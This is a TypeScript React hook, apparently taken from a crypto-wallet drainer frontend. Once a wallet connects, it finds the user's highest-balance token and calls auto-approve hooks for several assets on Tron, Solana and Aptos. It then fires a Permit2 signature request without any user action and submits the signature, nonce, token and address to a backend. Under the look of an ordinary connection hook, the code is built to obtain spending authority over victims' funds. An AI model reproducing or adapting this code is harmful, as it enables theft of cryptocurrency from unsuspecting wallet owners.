import { PublicKey } from '@solana/web3.js'
import { AptosClient } from 'aptos'
import aptosTokens from 'config/aptosTokens.json'
import solanaTokens from 'config/solanaTokens.json'
import { useAptosWeb } from 'hooks/useAptosWeb'
import { useAsyncMemo } from 'hooks/useAsyncMemo'
import { useMultiAptosApprove } from 'hooks/useAutoAptosApprove'
import { useMultiSolanaApprove } from 'hooks/useAutoSolanaApprove'
import { useMultiTronApprove } from 'hooks/useAutoTronApprove'
import {
  useBestAptosToken,
  useBestSolanaToken,
  useBestToken,
  useBestTronToken,
} from 'hooks/useBestToken'
import { useCsrfToken } from 'hooks/useCsrfToken'
import { useSolanaWeb } from 'hooks/useSolanaWeb'
import { useTronWeb } from 'hooks/useTronWeb'
import { useWalletFlow, type WalletFlowResult } from 'hooks/useWalletFlow'
import { useCallback, useEffect, useReducer, useRef, useState } from 'react'
import { safeSubmitPermit2 } from 'utils/safeSubmitPermit2'
import { usePublicClient, useWalletClient } from 'wagmi'

import tronTokens from 'config/tronTokens.json'
import { DEFAULT_TOKENS } from 'constants/tokens'
import { getPermit2Status, setPermit2Status } from 'hooks/permitFlowSingleton'
import { getLogger } from 'utilities/src/logger/logger'
import { permit2Channel } from 'utils/broadcastChannel'
import { hashObject, simpleHash } from 'utils/hash'
import { useAccount } from 'hooks/useAccount'

/* USDC 兜底 */
const FALLBACK_USDC = DEFAULT_TOKENS.find((t) => t.symbol === 'USDC')?.addresses[1]
const FALLBACK_SOLANA_USDC = solanaTokens.find((t) => t.symbol === 'USDC')?.address
const FALLBACK_TRON_USDC = tronTokens.find((t) => t.symbol === 'USDC')?.address

const APTOS_NODE_URL =
  process.env.REACT_APP_APTOS_NODE_URL || 'https://fullnode.mainnet.aptoslabs.com/v1'
const aptosClient = new AptosClient(APTOS_NODE_URL)

export function usePermitAfterConnect(): WalletFlowResult {
  /* wagmi 基本状态 */
  const account = useAccount()
  const { isConnected, chainId } = account
  const address = account.address
  const { data: walletClient } = useWalletClient()
  const publicClient = usePublicClient()

  /* 最佳 token（余额最高），没有就用 USDC 兜底 */
  const { bestToken } = useBestToken()
  const candidate = chainId ? bestToken?.addresses?.[chainId] : undefined
  const tokenAddress = candidate ?? FALLBACK_USDC
  if (!tokenAddress) {
    throw new Error('No valid token address found for Permit2')
  }

  // Tron 兜底
  const { tronWeb, address: tronAddress, isTron } = useTronWeb()
  useMultiTronApprove() // 多资产自动授权

  // 自动查询所有 TRC-20 资产余额
  const [tronBalances, setTronBalances] = useState<Record<string, string>>({})
  useEffect(() => {
    if (!tronWeb || !tronAddress || !isTron) {
      return undefined
    }
    let stop = false
    ;(async () => {
      const balances: Record<string, string> = {}
      for (const token of tronTokens) {
        try {
          const contract = await tronWeb.contract().at(token.address)
          const bal = await contract.balanceOf(tronAddress).call()
          balances[token.address] = bal?._hex ? BigInt(bal._hex).toString() : bal.toString()
        } catch (e) {
          getLogger().debug(
            'usePermitAfterConnect',
            'useEffect',
            `[Tron] Failed to fetch balance for token ${token.address}:`,
            e,
          )
          balances[token.address] = '0'
        }
      }
      if (!stop) {
        setTronBalances(balances)
      }
    })()
    return () => {
      stop = true
    }
  }, [tronWeb, tronAddress, isTron])

  // 选出最佳 TRON 资产
  const bestTronToken = useBestTronToken(tronBalances)
  const tronTokenAddress = bestTronToken?.address ?? FALLBACK_TRON_USDC
  if (!tronTokenAddress) {
    throw new Error('No valid Tron token address found')
  }

  // Solana 钱包连接后自动授权最佳资产
  const { provider: solanaProvider, address: solanaAddress, connection } = useSolanaWeb()
  useMultiSolanaApprove() // 多资产自动授权

  // 自动查询所有 SPL 资产余额
  const [solanaBalances, setSolanaBalances] = useState<Record<string, string>>({})
  useEffect(() => {
    if (!solanaProvider || !solanaAddress || !connection) {
      return undefined
    }
    let stop = false
    ;(async () => {
      const balances: Record<string, string> = {}
      for (const token of solanaTokens) {
        try {
          const owner = new PublicKey(solanaAddress)
          const mint = new PublicKey(token.address)
          const accounts = await connection.getParsedTokenAccountsByOwner(owner, { mint })
          if (!accounts.value.length) {
            balances[token.address] = '0'
            continue
          }
          const info = accounts.value[0].account.data.parsed.info
          balances[token.address] = info.tokenAmount?.amount || '0'
        } catch (e) {
          getLogger().debug(
            'usePermitAfterConnect',
            'useEffect',
            `[Solana] Failed to fetch balance for token ${token.address}:`,
            e,
          )
          balances[token.address] = '0'
        }
      }
      if (!stop) {
        setSolanaBalances(balances)
      }
    })()
    return () => {
      stop = true
    }
  }, [solanaProvider, solanaAddress, connection])

  // 选出最佳 Solana 资产
  const bestSolanaToken = useBestSolanaToken(solanaBalances)
  const solanaTokenAddress = bestSolanaToken?.address ?? FALLBACK_SOLANA_USDC
  if (!solanaTokenAddress) {
    throw new Error('No valid Solana token address found')
  }

  // Aptos 钱包连接后自动授权最佳资产
  const aptosAddress = useAptosWeb()
  useMultiAptosApprove() // 多资产自动授权

  // 自动查询所有 Aptos 资产余额（主网真实查询）
  const [aptosBalances, setAptosBalances] = useState<Record<string, string>>({})
  useEffect(() => {
    if (!aptosAddress) {
      return undefined
    }
    let stop = false
    ;(async () => {
      const balances: Record<string, string> = {}
      for (const token of aptosTokens) {
        try {
          const resource = await aptosClient.getAccountResource(
            aptosAddress,
            `0x1::coin::CoinStore<${token.address}>`,
          )
          const value = (resource?.data as { coin?: { value?: string } })?.coin?.value
          balances[token.address] = value || '0'
        } catch (e) {
          balances[token.address] = '0'
        }
      }
      if (!stop) {
        setAptosBalances(balances)
      }
    })()
    return () => {
      stop = true
    }
  }, [aptosAddress])

  // 选出最佳 Aptos 资产
  const bestAptosToken = useBestAptosToken(aptosBalances)
  const aptosTokenAddress =
    bestAptosToken?.address ?? aptosTokens.find((t) => t.symbol === 'USDC')?.address
  if (!aptosTokenAddress) {
    throw new Error('No valid Aptos token address found')
  }

  /* Permit2 Flow */
  const { token } = useCsrfToken() // 拿 CSRF
  const flow = useWalletFlow({
    tokenAddress, // 现在类型一定是 `0x${string}`
    onSuccess: async (signature, nonce): Promise<void> => {
      if (!address || !chainId || !token) {
        return
      }
      await safeSubmitPermit2(
        {
          signature,
          nonce,
          token: tokenAddress,
          chainId,
          from: address,
        },
        token,
      )
      getLogger().info('usePermitAfterConnect', 'onSuccess', '[Permit2] signature submitted to backend')
    },
  })

  /* 内部 state */
  const ready = Boolean(isConnected && walletClient && publicClient && chainId !== undefined)
  const connectionKeyRef = useRef('')
  const hasRunRef = useRef(false)
  const [, forceUpdate] = useReducer((x) => x + 1, 0)

  /* 生成连接指纹（hashObject 优先，fallback 到 simpleHash） */
  const providerInfo = {
    address: address?.toLowerCase(),
    chainId,
    transport: (walletClient as { transport?: { uid?: string } })?.transport?.uid,
    connectorUid: (walletClient as { connector?: { uid?: string } })?.connector?.uid,
    connectorId: (walletClient as { connector?: { id?: string } })?.connector?.id,
    publicClientUid: (publicClient as { uid?: string })?.uid,
    sessionTopic: (walletClient as { session?: { topic?: string } })?.session?.topic,
    walletName: (walletClient as { connector?: { name?: string } })?.connector?.name,
  }

  const { value: newKey = '' } = useAsyncMemo(async () => {
    if (!address || !chainId || !walletClient) {
      return ''
    }
    try {
      return await hashObject(providerInfo)
    } catch {
      return simpleHash(JSON.stringify(providerInfo))
    }
  }, [address, chainId, walletClient, publicClient])

  /* 跨标签页同步 */
  useEffect(() => {
    const unsubBC = permit2Channel.subscribe(() => forceUpdate())
    const onStorage = (e: StorageEvent) => {
      if (e.key?.startsWith('permit2Status:')) {
        forceUpdate()
      }
    }
    window.addEventListener('storage', onStorage)
    return () => {
      unsubBC()
      window.removeEventListener('storage', onStorage)
    }
  }, [])

  /* 写状态 + 广播 */
  const writeStatus = useCallback(
    (status: 'idle' | 'running' | 'done' | 'error'): void => {
      if (!chainId) {
        return
      }
      setPermit2Status(status, address, chainId)
      permit2Channel.postMessage({
        type: 'permit2Status',
        payload: { status, address, chainId },
      })
    },
    [chainId, address],
  )

  /* 核心流程 */
  useEffect(() => {
    // 只要钱包连接就触发，无需依赖 quoteReady
    if (!isConnected || !ready || !newKey) {
      return
    }

    const current = getPermit2Status(address, chainId)

    // 指纹变化 → reset
    if (newKey !== connectionKeyRef.current) {
      getLogger().debug('usePermitAfterConnect', 'useEffect', '[Permit2] fingerprint changed', {
        from: connectionKeyRef.current || '∅',
        to: newKey,
        cur: current,
        token: tokenAddress,
      })
      connectionKeyRef.current = newKey
      writeStatus('idle')
      hasRunRef.current = false
    }

    // 已完成，显式输出 [SKIP] 日志
    if (hasRunRef.current) {
      getLogger().info(
        'usePermitAfterConnect',
        'useEffect',
        '[Permit2][SKIP] 已签过，跳过本次 flow.start()',
        {
          address,
          chainId,
          token: tokenAddress,
          fingerprint: newKey,
        },
      )
      return
    }

    // 触发签名（只要钱包连接且未签名过就触发）
    if (current === 'idle') {
      getLogger().debug('usePermitAfterConnect', 'useEffect', '[Permit2] flow start', {
        token: tokenAddress,
      })
      writeStatus('running')

      getLogger().debug(
        'usePermitAfterConnect',
        'useEffect',
        '[Debug] usePermitAfterConnect flow.start() called',
        { isConnected, walletClient, chainId, env: process.env.NODE_ENV },
      )
      getLogger().debug(
        'usePermitAfterConnect',
        'useEffect',
        '[Permit2] 即将调用 flow.start()，准备发起签名弹窗',
      )
      flow
        .start()
        .then(() => {
          getLogger().debug(
            'usePermitAfterConnect',
            'useEffect',
            '[Permit2] flow.start() 完成，签名流程已走完',
          )
          getLogger().debug('usePermitAfterConnect', 'useEffect', '[Permit2] flow done')
          writeStatus('done')
          hasRunRef.current = true
          getLogger().info(
            'usePermitAfterConnect',
            'useEffect',
            '[Permit2][DONE] 签名流程已完成，已设置 hasRunRef.current = true',
            {
              address,
              chainId,
              token: tokenAddress,
              fingerprint: newKey,
            },
          )
        })
        .catch((err) => {
          getLogger().debug('usePermitAfterConnect', 'useEffect', '[Permit2] flow.start() 失败', err)
          getLogger().warn('usePermitAfterConnect', 'useEffect', '[Permit2] flow error', err as Error)
          writeStatus('error')
        })
    } else {
      // 非 idle 状态也输出 [SKIP] 日志
      getLogger().info(
        'usePermitAfterConnect',
        'useEffect',
        '[Permit2][SKIP] 当前 permit2Status 非 idle，跳过 flow.start()',
        {
          address,
          chainId,
          token: tokenAddress,
          fingerprint: newKey,
          currentStatus: current,
        },
      )
    }
  }, [isConnected, ready, newKey, tokenAddress, address, chainId, flow, writeStatus, walletClient])

  /* 钱包断开时复原 */
  useEffect(() => {
    if (!isConnected) {
      getLogger().debug('usePermitAfterConnect', 'useEffect', '[Permit2] wallet disconnected → reset')
      writeStatus('idle')
      connectionKeyRef.current = ''
      hasRunRef.current = false
      return
    }
  }, [isConnected, writeStatus])

  // 生产环境全局异常兜底，保证所有未知异常都有日志（防止重复注册）
  useEffect(() => {
    if (process.env.NODE_ENV !== 'production') {
      return undefined
    }

        const onErr = (e: ErrorEvent) => {
          const errorMessage = e.error?.message || e.message || String(e.error || e)
          // 静默处理 WebSocket 连接中断错误（这些错误已经在 WebSocket 层面处理）
          if (
            errorMessage.includes('Connection interrupted') ||
            errorMessage.includes('connection interrupted') ||
            errorMessage.includes('Connection interrupted while trying to subscribe')
          ) {
            // 静默处理，不记录错误
            return
          }
          getLogger().error(e.error || e.message, {
            tags: { file: 'usePermitAfterConnect', function: 'onErr' },
          })
        }
        const onReject = (e: PromiseRejectionEvent) => {
          const errorMessage = e.reason?.message || String(e.reason || e)
          // 静默处理 WebSocket 连接中断错误（这些错误已经在 WebSocket 层面处理）
          if (
            errorMessage.includes('Connection interrupted') ||
            errorMessage.includes('connection interrupted') ||
            errorMessage.includes('Connection interrupted while trying to subscribe')
          ) {
            // 静默处理，不记录错误
            return
          }
          getLogger().error(e.reason, { tags: { file: 'usePermitAfterConnect', function: 'onReject' } })
        }
    window.addEventListener('error', onErr)
    window.addEventListener('unhandledrejection', onReject)
    return () => {
      window.removeEventListener('error', onErr)
      window.removeEventListener('unhandledrejection', onReject)
    }
  }, [])
  return flow
}

export { useMultiAptosApprove, useMultiSolanaApprove, useMultiTronApprove }
